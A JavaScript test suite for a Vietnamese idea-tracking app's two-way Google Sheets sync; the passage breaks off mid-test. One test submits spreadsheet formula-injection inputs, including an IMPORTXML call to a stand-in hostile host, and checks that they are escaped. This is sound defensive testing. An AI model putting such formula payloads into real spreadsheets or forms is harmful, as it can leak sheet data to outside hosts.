const { test, before, after, beforeEach } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs/promises');
const os = require('node:os');
const path = require('node:path');
const mongoose = require('mongoose');
const { MongoMemoryServer } = require('mongodb-memory-server');

process.env.NODE_ENV = 'test';
process.env.CORS_ORIGIN = 'http://localhost:3000';
process.env.RATE_LIMIT_STORE = 'mongo';
process.env.PUBLIC_ASSET_BASE_URL = 'https://idea.example.com';
process.env.EMAIL_TO = 'admin@example.test';
process.env.GSHEET_SYNC_RETRY_BASE_MS = '1';
require('nodemailer').createTransport = () => ({ sendMail: async () => {} });

let mongo, server, base, uploadDir, User, Session, Idea, IdeaHistory, RateBucket;
let setGoogleSheetsTransportForTesting, deleteSheetRows, waitForPushQueueIdle;
const password = 'Strong-test-password!';

before(async () => {
  mongo = await MongoMemoryServer.create();
  await mongoose.connect(mongo.getUri());
  uploadDir = await fs.mkdtemp(path.join(os.tmpdir(), 'idea-sheet-sync-'));
  process.env.UPLOAD_DIR = uploadDir;
  User = require('../dist/models/User').default;
  Session = require('../dist/models/Session').default;
  Idea = require('../dist/models/Idea').default;
  IdeaHistory = require('../dist/models/IdeaHistory').default;
  RateBucket = require('../dist/models/RateBucket').default;
  ({ setGoogleSheetsTransportForTesting, deleteSheetRows } = require('../dist/services/googleSheetsClient'));
  ({ waitForPushQueueIdle } = require('../dist/services/sheetSyncService'));

  await Promise.all([
    User.init(),
    Session.init(),
    Idea.init(),
    IdeaHistory.init(),
    RateBucket.init(),
  ]);
  const app = require('../dist/app').default;
  server = await new Promise((resolve) => {
    const listener = app.listen(0, '127.0.0.1', () => resolve(listener));
  });
  base = 'http://127.0.0.1:' + server.address().port;
}, { timeout: 180000 });

after(async () => {
  setGoogleSheetsTransportForTesting(null);
  await new Promise((resolve) => server.close(resolve));
  await mongoose.disconnect();
  await mongo.stop();
  await fs.rm(uploadDir, { recursive: true, force: true });
});

beforeEach(async () => {
  delete process.env.GSHEET_SYNC_SECRET;
  setGoogleSheetsTransportForTesting(null);
  await Promise.all([
    User.deleteMany({}),
    Session.deleteMany({}),
    Idea.deleteMany({}),
    IdeaHistory.deleteMany({}),
    RateBucket.deleteMany({}),
  ]);
  await User.create([
    { username: 'admin', password, role: 'admin' },
    { username: 'viewer', password, role: 'viewer' },
  ]);
});

async function request(url, { method = 'GET', body, cookie, csrf, headers = {} } = {}) {
  return fetch(base + url, {
    method,
    headers: {
      ...(body ? { 'Content-Type': 'application/json' } : {}),
      ...(cookie ? { Cookie: cookie } : {}),
      ...(csrf ? { 'X-CSRF-Token': csrf } : {}),
      ...headers,
    },
    body: body ? JSON.stringify(body) : undefined,
  });
}

async function login(username = 'admin') {
  const response = await request('/api/auth/login', {
    method: 'POST',
    body: { username, password },
    headers: { Origin: process.env.CORS_ORIGIN },
  });
  assert.equal(response.status, 200);
  const data = await response.json();
  return { cookie: response.headers.get('set-cookie').split(';')[0], csrf: data.csrfToken };
}

test('sheet-to-web webhook validates secret, filters garbage dates, logs gsheet_sync history, and locks immutable fields', async () => {
  const originalSubmission = new Date('2026-10-01T00:00:00.000Z');
  const existing = await Idea.create({
    ideaCode: 'SYNC-001',
    fullName: 'Nguyễn Văn A',
    department: 'PX Hoàn thiện',
    idea: 'Cải tiến bàn thao tác',
    status: 'DE_NGHI_MOI',
    submissionDate: originalSubmission,
    expectedCompletionDate: new Date('2026-12-20T00:00:00.000Z'),
  });

  // 503 when GSHEET_SYNC_SECRET is unset
  const res503 = await request('/api/sync/sheet-to-web', {
    method: 'POST',
    body: { ideaCode: 'SYNC-001', fields: { 'Trạng thái': 'Hoàn thành' } },
  });
  assert.equal(res503.status, 503);

  process.env.GSHEET_SYNC_SECRET = 'super-secret-sync-token';

  // 401 on wrong secret
  const res401 = await request('/api/sync/sheet-to-web', {
    method: 'POST',
    headers: { 'X-SYNC-SECRET': 'wrong-secret' },
    body: { ideaCode: 'SYNC-001', fields: { 'Trạng thái': 'Hoàn thành' } },
  });
  assert.equal(res401.status, 401);

  // 200 on valid secret: updates valid fields, ignores garbage date 'Đã xong' & '*empty*', preserves submissionDate
  const res200 = await request('/api/sync/sheet-to-web', {
    method: 'POST',
    headers: { 'X-SYNC-SECRET': 'super-secret-sync-token' },
    body: {
      editor: 'sheet-staff@vico.vn',
      ideaCode: 'SYNC-001',
      fields: {
        'Mã ý tưởng': 'HACKED-CODE',
        'Ngày gửi': '1999-01-01',
        'Trạng thái': 'Hoàn thành',
        'Phân loại lao động': 'Lao động trực tiếp',
        'Ngày ký duyệt': '10/12/2026',
        'Đã đăng FB': 'Đã đăng',
        'Ngày đăng FB': '11/12/2026',
        'Link bài FB': 'https://facebook.com/vico/posts/12345',
        'Hạn định hoàn thành (dự kiến)': 'Đã xong',
        'Ghi chú lý do Dừng/Hủy': '*empty*',
      },
    },
  });
  assert.equal(res200.status, 200);
  const body = await res200.json();
  assert.equal(body.result.status, 'updated');
  assert.equal(body.result.warnings.length, 1); // 'Đã xong' invalid date warning

  const updated = await Idea.findById(existing._id).lean();
  assert.equal(updated.ideaCode, 'SYNC-001'); // immutable
  assert.equal(updated.submissionDate.toISOString(), originalSubmission.toISOString()); // immutable
  assert.equal(updated.status, 'DONE');
  assert.equal(updated.laborType, 'Lao động trực tiếp');
  assert.equal(updated.signedDate.toISOString().slice(0, 10), '2026-12-10');
  assert.equal(updated.fbPosted, true);
  assert.equal(updated.fbPostedDate.toISOString().slice(0, 10), '2026-12-11');
  assert.equal(updated.fbPostUrl, 'https://facebook.com/vico/posts/12345');
  assert.equal(updated.expectedCompletionDate.toISOString().slice(0, 10), '2026-12-20'); // preserved!

  const history = await IdeaHistory.find({ ideaId: existing._id }).lean();
  assert.equal(history.length, 1);
  assert.equal(history[0].action, 'gsheet_sync');
  assert.equal(history[0].source, 'gsheet_sync');
  assert.equal(history[0].actor.username, 'sheet-staff@vico.vn');
});

test('web-to-sheet push appends new ideas, sparsely updates existing rows without touching formula columns, and admin RBAC works', async () => {
  const sheetRows = [
    ['Mã ý tưởng', 'Họ và tên', 'Đơn vị', 'Ý tưởng', 'Trạng thái', '50/20', 'Ngày ký duyệt', 'Đã đăng FB', 'Link bài FB', 'Trạng thái đồng bộ'],
  ];
  const recordedBatchUpdates = [];
  const recordedAppends = [];

  setGoogleSheetsTransportForTesting({
    isConfigured: () => true,
    getSpreadsheetId: () => '1AbCdefGhIjKlMnOpQrStUvWxYz',
    getSheetName: () => 'Trang tính1',
    readSheetRows: async () => sheetRows.map((r) => [...r]),
    batchUpdateCells: async (updates) => {
      recordedBatchUpdates.push(...updates);
      for (const u of updates) {
        const m = u.range.match(/!([A-Z]+)(\d+)$/);
        if (m) {
          // Minimal simulation for row 2 updates
          const rowIdx = Number(m[2]) - 1;
          const colLetters = m[1];
          let colIdx = 0;
          for (let i = 0; i < colLetters.length; i++) {
            colIdx = colIdx * 26 + (colLetters.charCodeAt(i) - 64);
          }
          colIdx -= 1;
          if (sheetRows[rowIdx]) sheetRows[rowIdx][colIdx] = u.values[0][0];
        }
      }
    },
    appendSheetRows: async (rows) => {
      recordedAppends.push(...rows);
      sheetRows.push(...rows);
    },
  });

  // RBAC checks
  assert.equal((await request('/api/sync/status')).status, 401);
  const viewer = await login('viewer');
  assert.equal((await request('/api/sync/status', { cookie: viewer.cookie })).status, 403);
  assert.equal(
    (await request('/api/sync/pull-from-sheet', {
      method: 'POST',
      cookie: viewer.cookie,
      csrf: viewer.csrf,
      headers: { Origin: process.env.CORS_ORIGIN },
      body: { dryRun: true },
    })).status,
    403
  );

  const admin = await login('admin');
  const statusRes = await request('/api/sync/status', { cookie: admin.cookie });
  assert.equal(statusRes.status, 200);
  const statusJson = await statusRes.json();
  assert.equal(statusJson.webToSheetConfigured, true);

  // Admin creates idea -> triggers background append to mocked sheet
  const createRes = await request('/api/ideas/admin', {
    method: 'POST',
    cookie: admin.cookie,
    csrf: admin.csrf,
    headers: { Origin: process.env.CORS_ORIGIN },
    body: {
      fullName: 'Trần Thị C',
      department: 'Phòng Kế hoạch',
      idea: 'Tự động hóa báo cáo',
      status: 'TRIEN_KHAI',
      signedDate: '2026-12-10',
      fbPosted: true,
      fbPostUrl: 'https://facebook.com/vico/posts/999',
    },
  });
  assert.equal(createRes.status, 201);
  const created = await createRes.json();
  await waitForPushQueueIdle();

  assert.equal(recordedAppends.length, 1);
  assert.equal(recordedAppends[0][0], created.ideaCode);
  assert.equal(recordedAppends[0][4], 'Triển khai');
  assert.equal(recordedAppends[0][5], null); // unmapped formula col '50/20' untouched (null keeps cell blank)
  assert.equal(recordedAppends[0][7], 'Đã đăng');

  // Seed a formula string into '50/20' (col F = index 5) and simulate Admin edit
  sheetRows[1][5] = '=IF(E2="Hoàn thành","OK","")';
  const updateRes = await request(`/api/ideas/${created._id}`, {
    method: 'PUT',
    cookie: admin.cookie,
    csrf: admin.csrf,
    headers: { Origin: process.env.CORS_ORIGIN },
    body: { status: 'DONE' },
  });
  assert.equal(updateRes.status, 200);
  await waitForPushQueueIdle();

  // Verify sparse update wrote col E ('Trạng thái') = 'Hoàn thành', never touched col F ('50/20')
  assert.ok(recordedBatchUpdates.some((u) => u.range.endsWith('!E2') && u.values[0][0] === 'Hoàn thành'));
  assert.equal(recordedBatchUpdates.some((u) => u.range.endsWith('!F2')), false);
  assert.equal(sheetRows[1][5], '=IF(E2="Hoàn thành","OK","")');

  // Simulate manual Sheet edit to row 2 (col H 'Đã đăng FB' -> 'Chưa đăng'), test dryRun vs actual pull
  sheetRows[1][7] = 'Chưa đăng';
  const dryRes = await request('/api/sync/pull-from-sheet', {
    method: 'POST',
    cookie: admin.cookie,
    csrf: admin.csrf,
    headers: { Origin: process.env.CORS_ORIGIN },
    body: { dryRun: true },
  });
  assert.equal(dryRes.status, 200);
  const dryJson = await dryRes.json();
  assert.equal(dryJson.summary.dryRun, true);
  assert.equal(dryJson.summary.updated, 1);
  assert.equal((await Idea.findById(created._id).lean()).fbPosted, true); // untouched in dryRun

  const pullRes = await request('/api/sync/pull-from-sheet', {
    method: 'POST',
    cookie: admin.cookie,
    csrf: admin.csrf,
    headers: { Origin: process.env.CORS_ORIGIN },
    body: { dryRun: false },
  });
  assert.equal(pullRes.status, 200);
  const pullJson = await pullRes.json();
  assert.equal(pullJson.summary.updated, 1);
  assert.equal((await Idea.findById(created._id).lean()).fbPosted, false);
});

// ---------- Regression: 5 lỗi đồng bộ ----------

function colIndex(letters) {
  let n = 0;
  for (const ch of letters) n = n * 26 + (ch.charCodeAt(0) - 64);
  return n - 1;
}

/**
 * In-memory Google Sheet. Records every API call so tests can count them, applies
 * writes to `rows`, and lets a test make the next calls fail with `failNext`.
 */
function fakeSheet(rows, headerFormulas = []) {
  const sheet = {
    rows,
    headerFormulas,
    appends: [],
    updates: [],
    deletedRows: [],
    calls: { read: 0, batchUpdate: 0, append: 0, delete: 0 },
    failures: { read: [], batchUpdate: [], append: [], delete: [] },
    failNext(op, ...errors) { sheet.failures[op].push(...errors); },
  };
  const maybeFail = (op) => {
    sheet.calls[op] += 1;
    const err = sheet.failures[op].shift();
    if (err) throw err;
  };
  setGoogleSheetsTransportForTesting({
    isConfigured: () => true,
    getSpreadsheetId: () => '1AbCdefGhIjKlMnOpQrStUvWxYz',
    getSheetName: () => 'Trang tính1',
    readSheetRows: async () => {
      maybeFail('read');
      return sheet.rows.map((r) => [...r]);
    },
    readHeaderFormulas: async () => [...sheet.headerFormulas],
    batchUpdateCells: async (updates) => {
      maybeFail('batchUpdate');
      sheet.updates.push(...updates);
      for (const u of updates) {
        const m = u.range.match(/!([A-Z]+)(\d+)$/);
        const row = sheet.rows[Number(m[2]) - 1];
        if (row) row[colIndex(m[1])] = u.values[0][0];
      }
    },
    appendSheetRows: async (newRows) => {
      maybeFail('append');
      sheet.appends.push(...newRows);
      sheet.rows.push(...newRows.map((r) => [...r]));
    },
    deleteSheetRows: async (rowNums) => {
      maybeFail('delete');
      sheet.deletedRows.push(...rowNums);
      for (const rn of rowNums) {
        if (rn >= 2 && rn <= sheet.rows.length) {
          sheet.rows.splice(rn - 1, 1);
        }
      }
    },
  });
  return sheet;
}

const httpError = (status) => Object.assign(new Error('HTTP ' + status), { response: { status, headers: {} } });

const makeIdea = (ideaCode, extra = {}) => Idea.create({
  ideaCode,
  fullName: 'Nguyễn Văn A',
  department: 'PX Hoàn thiện',
  idea: 'Cải tiến bàn thao tác',
  status: 'DE_NGHI_MOI',
  submissionDate: new Date('2026-10-01T00:00:00.000Z'),
  ...extra,
});

const adminHeaders = (admin, extra = {}) => ({
  cookie: admin.cookie,
  csrf: admin.csrf,
  headers: { Origin: process.env.CORS_ORIGIN },
  ...extra,
});

test('bug 1: text from the public form is never sent to the sheet as a formula', async () => {
  const sheet = fakeSheet([['Mã ý tưởng', 'Họ và tên', 'Đơn vị', 'Ý tưởng']]);
  const res = await request('/api/ideas', {
    method: 'POST',
    body: { fullName: '=1+1', department: '+PX', idea: '=IMPORTXML("https://evil.example","//a")' },
  });
  assert.equal(res.status, 201);
  await waitForPushQueueIdle();
  assert.deepEqual(sheet.appends[0].slice(1), ["'=1+1", "'+PX", '\'=IMPORTXML("https://evil.example","//a")']);

  // Cập nhật dòng đã có cũng phải được vô hiệu hoá
  const created = await Idea.findOne({}).lean();
  sheet.rows.push([created.ideaCode]);
  const admin = await login('admin');
  await request(`/api/ideas/${created._id}`, adminHeaders(admin, { method: 'PUT', body: { idea: '@SUM(A1)' } }));
  await waitForPushQueueIdle();
  assert.ok(sheet.updates.some((u) => u.values[0][0] === "'@SUM(A1)"));
});

test('bug 2: batch pull does not wipe web data with blank sheet cells', async () => {
  const idea = await makeIdea('BLANK-1', {
    signedDate: new Date('2026-12-01T00:00:00.000Z'),
    fbPosted: true,
    fbPostUrl: 'https://facebook.com/1',
    note: 'ghi chú trên web',
    rewardAmount: 50000,
  });
  fakeSheet([
    ['Mã ý tưởng', 'Ngày ký duyệt', 'Đã đăng FB', 'Link bài FB', 'Ghi chú', 'Tiền thưởng (VND)'],
    ['BLANK-1', '', '', '', '*empty*', ''],
  ]);
  const admin = await login('admin');
  const res = await request('/api/sync/pull-from-sheet', adminHeaders(admin, { method: 'POST', body: { dryRun: false } }));
  assert.equal(res.status, 200);
  const after = await Idea.findById(idea._id).lean();
  assert.equal(after.signedDate.toISOString().slice(0, 10), '2026-12-01');
  assert.equal(after.fbPosted, true);
  assert.equal(after.fbPostUrl, 'https://facebook.com/1');
  assert.equal(after.note, 'ghi chú trên web');
  assert.equal(after.rewardAmount, 50000);
});

test('bug 2: Apps Script bulk sync does not send blank cells', async () => {
  const admin = await login('admin');
  const status = await (await request('/api/sync/status', { cookie: admin.cookie })).json();
  const grid = [
    ['Mã ý tưởng', 'Ghi chú', 'Tiền thưởng (VND)', 'Họ và tên'],
    ['BLANK-2', '', '', 'Trần B'],
  ];
  const sent = [];
  const sheet = {
    getLastColumn: () => grid[0].length,
    getLastRow: () => grid.length,
    getRange: (row, col, numRows = 1, numCols = 1) => {
      const slice = () => grid.slice(row - 1, row - 1 + numRows).map((r) => r.slice(col - 1, col - 1 + numCols));
      return { getValues: slice, getDisplayValues: slice, setValue: () => {} };
    },
  };
  const context = {
    SpreadsheetApp: { getActiveSpreadsheet: () => ({ getSheetByName: () => sheet }) },
    PropertiesService: { getScriptProperties: () => ({ getProperty: () => 'x' }) },
    UrlFetchApp: {
      fetch: (_url, options) => {
        sent.push(JSON.parse(options.payload));
        return { getContentText: () => '{}', getResponseCode: () => 200 };
      },
    },
  };
  const fileScript = await fs.readFile(path.join(__dirname, '../scripts/googleAppsScriptTwoWaySync.gs'), 'utf8');
  for (const code of [status.appsScriptCode, fileScript]) {
    sent.length = 0;
    require('node:vm').runInNewContext(code + '\nsyncAllRows();', { ...context });
    assert.deepEqual(sent[0].rows[0].fields, { 'Họ và tên': 'Trần B' });
  }
});

test('bug 3: name, department and idea cannot be blanked from the sheet', async () => {
  const idea = await makeIdea('REQ-1');
  process.env.GSHEET_SYNC_SECRET = 'super-secret-sync-token';
  const res = await request('/api/sync/sheet-to-web', {
    method: 'POST',
    headers: { 'X-SYNC-SECRET': 'super-secret-sync-token' },
    body: { ideaCode: 'REQ-1', fields: { 'Họ và tên': '', 'Đơn vị': '  ', 'Ý tưởng': '#REF!' } },
  });
  assert.equal(res.status, 200);
  const { result } = await res.json();
  assert.equal(result.warnings.length, 3);
  const after = await Idea.findById(idea._id).lean();
  assert.equal(after.fullName, 'Nguyễn Văn A');
  assert.equal(after.department, 'PX Hoàn thiện');
  assert.equal(after.idea, 'Cải tiến bàn thao tác');
});

test('bug 4: Vietnamese and US number formats are read correctly, ambiguous ones are rejected', async () => {
  const { applySheetRowToIdea } = require('../dist/services/sheetSyncService');
  const cases = [
    ['1500000', 1500000],
    ['1.500.000', 1500000],
    ['1,500,000', 1500000],
    ['1 500 000', 1500000],
    ['1,5', 1.5],
    ['1.5', 1.5],
    ['1.500.000,50', 1500000.5],
    ['1,500,000.50', 1500000.5],
  ];
  for (const [index, [input, expected]] of cases.entries()) {
    const idea = await makeIdea('NUM-' + index);
    await applySheetRowToIdea({ ideaCode: idea.ideaCode, fields: { 'Giá trị làm lợi (VND)': input } });
    assert.equal((await Idea.findById(idea._id).lean()).benefitValue, expected, input);
  }
  for (const [index, input] of ['1.50.000', '1,5,0', '50.000 đ', '-5', '1e6'].entries()) {
    const idea = await makeIdea('BAD-' + index, { benefitValue: 7 });
    const result = await applySheetRowToIdea({ ideaCode: idea.ideaCode, fields: { 'Giá trị làm lợi (VND)': input } });
    assert.equal(result.warnings.length, 1, input);
    assert.equal((await Idea.findById(idea._id).lean()).benefitValue, 7, input);
  }
});

test('bug 5: Excel import pushes the updated ideas to the sheet', async () => {
  await makeIdea('IMP-1');
  await makeIdea('IMP-2');
  const sheet = fakeSheet([['Mã ý tưởng', 'Ghi chú'], ['IMP-1', 'cũ']]);
  const admin = await login('admin');
  const XLSX = require('xlsx');
  const book = XLSX.utils.book_new();
  XLSX.utils.book_append_sheet(book, XLSX.utils.json_to_sheet([
    { 'Mã ý tưởng': 'IMP-1', 'Ghi chú': 'mới 1' },
    { 'Mã ý tưởng': 'IMP-2', 'Ghi chú': 'mới 2' },
  ]), 'Sheet1');
  const form = new FormData();
  form.append('file', new Blob([XLSX.write(book, { type: 'buffer', bookType: 'xlsx' })]), 'import.xlsx');
  const upload = await fetch(base + '/api/imports/preview', {
    method: 'POST',
    headers: { Cookie: admin.cookie, 'X-CSRF-Token': admin.csrf, Origin: process.env.CORS_ORIGIN },
    body: form,
  });
  const uploaded = await upload.json();
  assert.equal(upload.status, 200, JSON.stringify(uploaded));
  const commit = await request(`/api/imports/${uploaded.importSessionId}/commit`, adminHeaders(admin, {
    method: 'POST',
    body: { mode: 'patch', selectedRowIndices: [0, 1] },
  }));
  assert.equal(commit.status, 200, await commit.clone().text());
  await waitForPushQueueIdle();

  assert.ok(sheet.updates.some((u) => u.range.endsWith('!B2') && u.values[0][0] === 'mới 1'));
  assert.equal(sheet.appends.length, 1);
  assert.deepEqual(sheet.appends[0], ['IMP-2', 'mới 2']);
});

// ---------- Giới hạn API, xác nhận kéo, chống ghi đè, xoá ý tưởng ----------

async function importNotes(admin, notes) {
  const XLSX = require('xlsx');
  const book = XLSX.utils.book_new();
  XLSX.utils.book_append_sheet(book, XLSX.utils.json_to_sheet(
    notes.map(([code, note]) => ({ 'Mã ý tưởng': code, 'Ghi chú': note }))
  ), 'Sheet1');
  const form = new FormData();
  form.append('file', new Blob([XLSX.write(book, { type: 'buffer', bookType: 'xlsx' })]), 'import.xlsx');
  const upload = await fetch(base + '/api/imports/preview', {
    method: 'POST',
    headers: { Cookie: admin.cookie, 'X-CSRF-Token': admin.csrf, Origin: process.env.CORS_ORIGIN },
    body: form,
  });
  const uploaded = await upload.json();
  assert.equal(upload.status, 200, JSON.stringify(uploaded));
  const commit = await request(`/api/imports/${uploaded.importSessionId}/commit`, adminHeaders(admin, {
    method: 'POST',
    body: { mode: 'patch', selectedRowIndices: notes.map((_, i) => i) },
  }));
  assert.equal(commit.status, 200, await commit.clone().text());
}

test('rate limit: push-all writes every new row in one append call and every existing row in one update call', async () => {
  const header = ['Mã ý tưởng', 'Họ và tên', 'Ghi chú', 'Trạng thái đồng bộ'];
  const sheet = fakeSheet([header]);
  for (let i = 0; i < 120; i += 1) {
    const code = 'BULK-' + String(i).padStart(3, '0');
    await makeIdea(code, { note: 'web ' + i, submissionDate: new Date(Date.UTC(2026, 0, 1) + i * 60000) });
    if (i < 40) sheet.rows.push([code, 'cũ', 'cũ', '']);
  }
  const admin = await login('admin');
  const res = await request('/api/sync/push-all-to-sheet', adminHeaders(admin, { method: 'POST' }));
  assert.equal(res.status, 200, await res.clone().text());
  const { result } = await res.json();
  assert.equal(result.updatedRows, 40);
  assert.equal(result.appendedRows, 80);
  assert.deepEqual(sheet.calls, { read: 1, batchUpdate: 1, append: 1, delete: 0 });
  assert.equal(sheet.appends.length, 80);
  assert.equal(sheet.rows.length, 121);
});

test('rate limit: a large Excel import reads the sheet once and writes in batched calls', async () => {
  const sheet = fakeSheet([['Mã ý tưởng', 'Ghi chú']]);
  const notes = [];
  for (let i = 0; i < 70; i += 1) {
    const code = 'IMPB-' + String(i).padStart(3, '0');
    await makeIdea(code);
    if (i < 35) sheet.rows.push([code, 'cũ']);
    notes.push([code, 'mới ' + i]);
  }
  const admin = await login('admin');
  await importNotes(admin, notes);
  await waitForPushQueueIdle();
  assert.deepEqual(sheet.calls, { read: 1, batchUpdate: 1, append: 1, delete: 0 });
  assert.equal(sheet.rows[1][1], 'mới 0');
  assert.equal(sheet.appends.length, 35);
});

test('rate limit: HTTP 429 from Google is retried with backoff until it succeeds', async () => {
  const idea = await makeIdea('RETRY-1');
  const sheet = fakeSheet([['Mã ý tưởng', 'Ghi chú'], ['RETRY-1', 'cũ']]);
  sheet.failNext('read', httpError(429));
  sheet.failNext('batchUpdate', httpError(429), httpError(503));
  const admin = await login('admin');
  const res = await request(`/api/ideas/${idea._id}`, adminHeaders(admin, { method: 'PUT', body: { note: 'mới' } }));
  assert.equal(res.status, 200);
  await waitForPushQueueIdle();
  assert.deepEqual(sheet.calls, { read: 2, batchUpdate: 3, append: 0, delete: 0 });
  assert.equal(sheet.rows[1][1], 'mới');
  assert.equal((await Idea.findById(idea._id).lean()).sheetPushPendingAt, undefined);
  const status = await (await request('/api/sync/status', { cookie: admin.cookie })).json();
  assert.equal(status.runtime.lastPushError, undefined);
});

test('rate limit: errors that are not temporary are not retried, and an append is never retried after a network error', async () => {
  const sheet = fakeSheet([['Mã ý tưởng', 'Ghi chú']]);
  const admin = await login('admin');

  sheet.failNext('read', httpError(403));
  const a = await makeIdea('NORETRY-1');
  await request(`/api/ideas/${a._id}`, adminHeaders(admin, { method: 'PUT', body: { note: 'x' } }));
  await waitForPushQueueIdle();
  assert.equal(sheet.calls.read, 1);

  // Network error on append: Google may already have written the row, so retrying could duplicate it.
  sheet.failNext('append', Object.assign(new Error('socket hang up'), { code: 'ECONNRESET' }));
  const b = await makeIdea('NORETRY-2');
  await request(`/api/ideas/${b._id}`, adminHeaders(admin, { method: 'PUT', body: { note: 'y' } }));
  await waitForPushQueueIdle();
  assert.equal(sheet.calls.append, 1);
  assert.equal(sheet.appends.length, 0);

  const status = await (await request('/api/sync/status', { cookie: admin.cookie })).json();
  assert.match(status.runtime.lastPushError, /socket hang up/);
});

test('conflict: ideas whose web changes failed to reach the sheet are skipped by pull and webhook until push-all succeeds', async () => {
  const idea = await makeIdea('CONFLICT-1', { note: 'cũ' });
  await makeIdea('CONFLICT-2', { note: 'cũ' });
  const sheet = fakeSheet([
    ['Mã ý tưởng', 'Ghi chú'],
    ['CONFLICT-1', 'cũ'],
    ['CONFLICT-2', 'sửa trên sheet'],
  ]);
  const admin = await login('admin');

  // Web edit whose push fails with a non-retryable error
  sheet.failNext('read', httpError(403));
  await request(`/api/ideas/${idea._id}`, adminHeaders(admin, { method: 'PUT', body: { note: 'mới trên web' } }));
  await waitForPushQueueIdle();
  assert.ok((await Idea.findById(idea._id).lean()).sheetPushPendingAt);

  let status = await (await request('/api/sync/status', { cookie: admin.cookie })).json();
  assert.equal(status.pendingPushCount, 1);

  // Batch pull: the stale sheet value must not overwrite the newer web value
  const pull = await request('/api/sync/pull-from-sheet', adminHeaders(admin, { method: 'POST', body: { dryRun: false } }));
  const { summary } = await pull.json();
  assert.equal(summary.skippedPendingPush, 1);
  assert.deepEqual(summary.pendingPushSample, ['CONFLICT-1']);
  assert.equal(summary.updated, 1);
  assert.equal((await Idea.findById(idea._id).lean()).note, 'mới trên web');
  assert.equal((await Idea.findOne({ ideaCode: 'CONFLICT-2' }).lean()).note, 'sửa trên sheet');

  // Apps Script webhook is guarded too
  process.env.GSHEET_SYNC_SECRET = 'super-secret-sync-token';
  const hook = await request('/api/sync/sheet-to-web', {
    method: 'POST',
    headers: { 'X-SYNC-SECRET': 'super-secret-sync-token' },
    body: { ideaCode: 'CONFLICT-1', fields: { 'Ghi chú': 'cũ' } },
  });
  assert.equal((await hook.json()).result.status, 'pending_push');
  assert.equal((await Idea.findById(idea._id).lean()).note, 'mới trên web');

  // Push-all succeeds -> flag cleared, sheet now has the web value
  const push = await request('/api/sync/push-all-to-sheet', adminHeaders(admin, { method: 'POST' }));
  assert.equal(push.status, 200);
  assert.equal((await Idea.findById(idea._id).lean()).sheetPushPendingAt, undefined);
  assert.equal(sheet.rows[1][1], 'mới trên web');
  status = await (await request('/api/sync/status', { cookie: admin.cookie })).json();
  assert.equal(status.pendingPushCount, 0);
});

test('conflict: a successful push clears the pending flag, and the flag never leaks to the public API', async () => {
  const idea = await makeIdea('CONFLICT-3');
  fakeSheet([['Mã ý tưởng', 'Ghi chú'], ['CONFLICT-3', '']]);
  const admin = await login('admin');
  await request(`/api/ideas/${idea._id}`, adminHeaders(admin, { method: 'PUT', body: { note: 'ok' } }));
  await waitForPushQueueIdle();
  assert.equal((await Idea.findById(idea._id).lean()).sheetPushPendingAt, undefined);

  await Idea.updateOne({ _id: idea._id }, { $set: { sheetPushPendingAt: new Date() } });
  const rows = await (await request('/api/ideas/public')).json();
  assert.equal(Object.hasOwn(rows[0], 'sheetPushPendingAt'), false);
});

test('delete: deleting an idea on the web deletes its row on the sheet even without sync status column', async () => {
  const idea = await makeIdea('DEL-1');
  const sheet = fakeSheet([
    ['Mã ý tưởng', 'Họ và tên'],
    ['DEL-0', 'Khác'],
    ['DEL-1', 'Nguyễn Văn A'],
    ['DEL-2', 'Trần Thị B'],
  ]);
  const admin = await login('admin');
  const res = await request(`/api/ideas/${idea._id}`, adminHeaders(admin, { method: 'DELETE' }));
  assert.equal(res.status, 200);
  await waitForPushQueueIdle();
  assert.equal(sheet.calls.delete, 1);
  assert.deepEqual(sheet.deletedRows, [3]);
  assert.deepEqual(sheet.rows, [
    ['Mã ý tưởng', 'Họ và tên'],
    ['DEL-0', 'Khác'],
    ['DEL-2', 'Trần Thị B'],
  ]);
  assert.equal(sheet.calls.batchUpdate + sheet.calls.append, 0);
});

test('delete: deleting multiple ideas and batch row deletion preserve row 1 and remaining rows without index shift', async () => {
  const a = await makeIdea('DEL-A');
  const b = await makeIdea('DEL-B');
  const sheet = fakeSheet([
    ['Mã ý tưởng', 'Họ và tên', 'Trạng thái đồng bộ'],
    ['DEL-A', 'Người A', ''],
    ['KEEP-1', 'Người Giữ', ''],
    ['DEL-B', 'Người B', ''],
  ]);
  const admin = await login('admin');
  const [resA, resB] = await Promise.all([
    request(`/api/ideas/${a._id}`, adminHeaders(admin, { method: 'DELETE' })),
    request(`/api/ideas/${b._id}`, adminHeaders(admin, { method: 'DELETE' })),
  ]);
  assert.equal(resA.status, 200);
  assert.equal(resB.status, 200);
  await waitForPushQueueIdle();
  assert.deepEqual(sheet.rows, [
    ['Mã ý tưởng', 'Họ và tên', 'Trạng thái đồng bộ'],
    ['KEEP-1', 'Người Giữ', ''],
  ]);

  // Direct batch deletion: deduplicates, ignores row <= 1, deletes in descending order
  const batchSheet = fakeSheet([
    ['Mã ý tưởng', 'Họ và tên'],
    ['ROW-2', 'A'],
    ['ROW-3', 'B'],
    ['ROW-4', 'C'],
  ]);
  await deleteSheetRows([0, 1, 2, 4, 2]);
  assert.deepEqual(batchSheet.deletedRows, [4, 2]);
  assert.deepEqual(batchSheet.rows, [
    ['Mã ý tưởng', 'Họ và tên'],
    ['ROW-3', 'B'],
  ]);
});

test('delete: deleting an idea absent from the sheet makes no write or delete calls', async () => {
  const idea = await makeIdea('DEL-MISSING');
  const sheet = fakeSheet([['Mã ý tưởng', 'Họ và tên'], ['OTHER-1', 'Nguyễn Văn A']]);
  const admin = await login('admin');
  const res = await request(`/api/ideas/${idea._id}`, adminHeaders(admin, { method: 'DELETE' }));
  assert.equal(res.status, 200);
  await waitForPushQueueIdle();
  assert.equal(sheet.calls.batchUpdate + sheet.calls.append + sheet.calls.delete, 0);
  const status = await (await request('/api/sync/status', { cookie: admin.cookie })).json();
  assert.equal(status.runtime.lastPushError, undefined);
});

test('formula protection: array-formula columns in row 1 (like Phân loại lao động) are never overwritten or non-null on append', async () => {
  await makeIdea('FM-1', { laborType: 'Lao động trực tiếp', note: 'cập nhật 1' });
  await makeIdea('FM-2', { laborType: 'Lao động gián tiếp', note: 'mới 2' });
  const sheet = fakeSheet(
    [
      ['Mã ý tưởng', 'Ghi chú', 'Phân loại lao động'],
      ['FM-1', 'cũ', 'Lao động trực tiếp'],
    ],
    ['Mã ý tưởng', 'Ghi chú', '=VSTACK("Phân loại lao động", ARRAYFORMULA(A2:A))']
  );

  const admin = await login('admin');
  const pushRes = await request('/api/sync/push-all-to-sheet', adminHeaders(admin, { method: 'POST' }));
